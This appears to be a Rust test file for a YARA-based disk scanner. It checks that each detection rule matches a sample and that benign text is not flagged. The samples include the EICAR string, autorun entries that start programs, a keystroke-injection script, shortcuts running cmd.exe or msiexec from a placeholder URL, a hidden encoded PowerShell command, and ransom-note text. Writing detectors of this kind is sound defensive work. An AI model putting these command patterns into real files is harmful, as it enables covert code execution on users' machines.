//! Each rule finds its example, and leaves ordinary text alone.

use std::path::Path;

fn matches(data: &[u8]) -> Vec<String> {
    let rules =
        aegis_analysis::load_rules(&[Path::new(env!("CARGO_MANIFEST_DIR")).join("../rules")])
            .unwrap();
    // Somewhere inside of a disk, not at its start.
    let mut disk = vec![0u8; 5000];
    disk.extend(data);
    disk.resize(disk.len() + 5000, 0);
    let mut scanner = yara_x::Scanner::new(&rules);
    let results = scanner.scan(&disk).unwrap();
    results.matching_rules().map(|r| r.identifier().to_owned()).collect()
}

fn wide(text: &str) -> Vec<u8> {
    text.encode_utf16().flat_map(u16::to_le_bytes).collect()
}

fn shortcut(command: &str) -> Vec<u8> {
    let mut data = b"\x4c\0\0\0\x01\x14\x02\0\0\0\0\0\xc0\0\0\0\0\0\0\x46".to_vec();
    data.resize(200, 1);
    data.extend(wide(command));
    data
}

#[test]
fn every_rule_finds_its_example() {
    // Taken apart, so that antivirus programs leave this file alone.
    let eicar =
        ["X5O!P%@AP[4\\PZX54(P^)7CC)7}", "$EICAR", "-STANDARD-ANTIVIRUS-TEST-FILE!$H+H*"].concat();
    let encoded = format!("powershell.exe -NoP -W 1 -enc {}", "QUJD".repeat(20));
    let examples: Vec<(&str, Vec<u8>)> = vec![
        ("Aegis_Test_Marker", b"AEGIS-HARMLESS-TEST-MARKER-5f1c0d2e".to_vec()),
        ("EICAR_Test_File", eicar.into_bytes()),
        ("Autorun_Starts_Program", b"[AutoRun]\r\nicon=a.ico\r\nopen=setup.exe\r\n".to_vec()),
        ("Autorun_Starts_Program", b"[autorun]\r\nshell\\open\\command=x.exe".to_vec()),
        (
            "Keystroke_Injection_Script",
            b"DELAY 1000\r\nGUI r\r\nDELAY 200\r\nSTRING hello\r\n".to_vec(),
        ),
        ("Shortcut_Runs_Shell", shortcut("cmd.exe /c start x")),
        ("Shortcut_Runs_Shell", shortcut("msiexec /q /i http://example.invalid/a")),
        ("PowerShell_Hidden_Download", encoded.into_bytes()),
        ("Ransom_Note", b"All your files have been encrypted! Send 1 Bitcoin to".to_vec()),
        ("Ransom_Note", wide("Your documents and files are encrypted. Buy the decryptor.")),
    ];
    for (rule, data) in &examples {
        assert_eq!(matches(data), [*rule]);
    }
    let rules =
        aegis_analysis::load_rules(&[Path::new(env!("CARGO_MANIFEST_DIR")).join("../rules")])
            .unwrap();
    for rule in rules.iter() {
        assert!(
            examples.iter().any(|(name, _)| *name == rule.identifier()),
            "{} has no example",
            rule.identifier()
        );
    }
}

#[test]
fn ordinary_content_is_left_alone() {
    for data in [
        b"[autorun]\r\nicon=drive.ico\r\nlabel=My disk\r\n".to_vec(),
        b"There was a DELAY 5\nin the STRING section".to_vec(),
        b"Run powershell -File backup.ps1 every day".to_vec(),
        b"Make sure your files are encrypted before you travel.".to_vec(),
        shortcut("C:\\Program Files\\Editor\\editor.exe"),
        b"cmd /c dir".to_vec(),
    ] {
        assert_eq!(matches(&data), Vec::<String>::new());
    }
}
